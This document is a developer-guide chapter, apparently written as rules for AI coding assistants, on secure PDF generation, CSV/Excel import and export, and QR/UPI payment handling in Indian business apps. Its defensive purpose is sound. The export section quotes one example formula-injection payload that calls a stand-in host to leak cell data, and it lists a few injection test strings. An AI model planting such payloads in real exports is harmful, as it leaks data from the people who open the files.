# 35. Documents, imports and exports

Real business apps constantly move data in and out: PDF GST invoices, booking receipts, event tickets with QR codes, CSV bulk product/student uploads, Excel reports for the client's accountant, and print-ready daily schedules. Every one of those has subtle security traps (CSV formula injection, SSRF in HTML-to-PDF, memory crashes, unauthorized export URLs) and Indian font headaches.

## Rules for the AI

1. Never pass unescaped user input into an HTML-to-PDF renderer or headless browser — unsanitized HTML turns PDF generation into SSRF (reading internal cloud metadata) and local file disclosure!
2. Neutralize **CSV/Excel formula injection** whenever exporting user-supplied text (prefix cells starting with `=`, `+`, `-`, `@`, tab or CR with `'`).
3. Authorize and audit every export: enforce the same row/tenant/column permissions as the UI, cap size or stream via a background job, serve via short-lived signed private URLs, and write an audit log entry (`25-admin-panels-and-dashboards.md`).
4. Treat every uploaded CSV/XLSX as untrusted: cap file size and row count, validate every row with Zod, run a dry-run preview before committing, and make imports atomic or idempotent so re-uploading doesn't duplicate rows.
5. Never treat a static UPI payment link or QR code (`upi://pay?...`) as proof of payment — payment confirmation still requires a verified gateway webhook or manual bank reconciliation (`19-payments-email-files-jobs.md`).

## PDF generation

| Approach | Best for | Watch out for |
| --- | --- | --- |
| Clean HTML page + `@media print` CSS | Simple daily schedules, order slips, packing lists printed from `/admin` | Browser print margins/headers vary slightly; zero server cost |
| [React-PDF](https://react-pdf.org/) (`@react-pdf/renderer`) | Invoices, receipts, certificates generated directly in serverless Node | Uses subset layout primitives (flexbox), not full browser CSS; embed TTF/OTF fonts explicitly for `₹` symbol and Indian scripts! |
| Playwright / Puppeteer headless Chromium | Complex designed reports, exact multi-page HTML/CSS invoices | Heavy RAM/cold-start on serverless! Run in a dedicated container/worker or use a managed PDF API; block outbound network requests except your own static assets to stop SSRF |

PDF gotchas that break Indian apps:

- The **₹ (Rupee)** symbol renders as a blank square (`□`) in built-in PDF Helvetica/Times fonts! Always bundle and register a Unicode font that includes `U+20B9` (e.g. `Noto Sans`, `Inter`, `Roboto`) and matching script fonts (`Noto Sans Devanagari`, `Noto Sans Kannada`, etc.) when printing Indian names/addresses.
- Freeze/snapshot generated tax invoices in private object storage (`<org_id>/invoices/<fy>/<invoice_no>.pdf`) upon issue so future template edits or price changes never alter an already-issued GST invoice (`27-ecommerce.md`).
- Generate sequential, gapless invoice numbers inside a locked Postgres counter table per financial year — never with `MAX(id) + 1` in app code (race condition!).
- Use crisp monochrome-friendly layouts and page-break rules (`break-inside: avoid` on table rows and totals) so accountants can print cleanly on A4 paper.

## Safe CSV and Excel imports

Every import workflow should follow 4 steps:

1. **Template download:** give admins a sample CSV/XLSX matching exact expected columns, plus one example row and formatting notes (date `YYYY-MM-DD`, phone `+91...`, no currency symbols in price cells).
2. **Parse & dry-run:** cap file size (e.g. 5 MB) and row count (e.g. 5,000 rows per batch; larger files go to background job). Validate every column with Zod, trim whitespace, detect duplicate keys inside the file AND against existing DB rows, and show a summary preview ("42 new, 3 updates, 2 errors — row 14: invalid email, row 27: negative price") **before** writing anything.
3. **Commit safely:** support user choice ("Skip invalid rows" vs "All or nothing") inside a transaction or chunked upsert keyed on a natural unique key (SKU, email, external ID) so retrying a failed upload does not duplicate rows.
4. **Error report:** let the user download a CSV of rejected rows with the exact error reason column so they can fix and re-upload.

Security notes:

- Protect against prototype pollution (`__proto__`, `constructor` column headers) and billion-laughs/zip-bomb XLSX files (cap uncompressed size/rows and keep spreadsheet libraries patched — e.g. check known advisories on SheetJS/`xlsx` versions; prefer actively maintained npm builds or `exceljs`).
- Validate MIME type and extension; never trust header names blindly — map allowlisted headers explicitly.
- Delete temporary uploaded import files promptly once processed (do not leave sensitive customer spreadsheets sitting in buckets forever).

## Safe CSV, Excel and JSON exports

- **Formula injection (DDE/CSV injection):** an attacker enters `=HYPERLINK("https://evil.example/?d="&A1,"Click")` as their customer name; when the client opens the exported CSV in Excel or Google Sheets, it executes! Always sanitize string cells before serializing:

```ts
export function escapeCsvCell(raw: unknown): string {
  const s = String(raw ?? "");
  const safe = /^[=+\-@\t\r]/.test(s) ? `'${s}` : s;
  return `"${safe.replaceAll('"', '""')}"`;
}
```

- **UTF-8 BOM:** prepend `\uFEFF` for CSVs intended for Microsoft Excel on Windows so `₹` and Indian scripts open properly instead of garbled mojibake.
- **Explicit column allowlist:** never dump raw DB rows (`SELECT *`) into an export — strip `password_hash`, tokens, internal notes and unrelated tenant fields.
- **Large exports:** stream response or run in a background job, write the file to a private bucket with expiry cleanup (e.g. 24 h), email the requester a short-lived signed download link, and log the export in `audit_logs` (who, row count, filter used).
- **Rate limit** bulk exports and consider step-up MFA for exporting full customer lists.

## QR codes and UPI payment links

- **Check-in tickets / verification QR codes:** encode an unguessable opaque token or signed JWT/HMAC (NOT sequential `booking_id=42`), verify status server-side on scan, and mark scanned atomically (`UPDATE ... SET checked_in_at = now() WHERE id = $1 AND checked_in_at IS NULL`) so one ticket cannot be reused twice at the gate!
- **UPI deep links (`upi://pay?pa=...&pn=...&am=...&cu=INR&tn=...`):** useful for small informal invoices or zero-fee QR signage, **BUT** there is NO automatic secure webhook notifying your server when someone pays a plain static/personal UPI QR, and fake screenshot scams are common. Use a payment gateway (Razorpay/Cashfree/PhonePe/Stripe) dynamic QR + verified webhook whenever automatic order fulfillment is required!

## How to verify

- [ ] Exporting a record whose name starts with `=1+1` or `@SUM(A1)` opens in Excel/Sheets as literal text (prefixed safely), never a formula.
- [ ] Exported PDF invoice renders `₹` and any non-Latin test names cleanly without blank squares or broken tables on A4.
- [ ] CSV opened in Excel on Windows displays `₹` and UTF-8 names properly.
- [ ] HTML/script injected into a customer name or note cannot execute inside Playwright PDF generation or trigger outbound requests.
- [ ] Re-uploading the same import CSV updates/skips cleanly without duplicates; bad rows produce a downloadable error report.
- [ ] Exporting as a normal user or Staff role cannot leak columns or rows outside their permission scope; export action appears in `audit_logs`.
- [ ] Scanning the same event/booking QR ticket twice rejects the second scan.
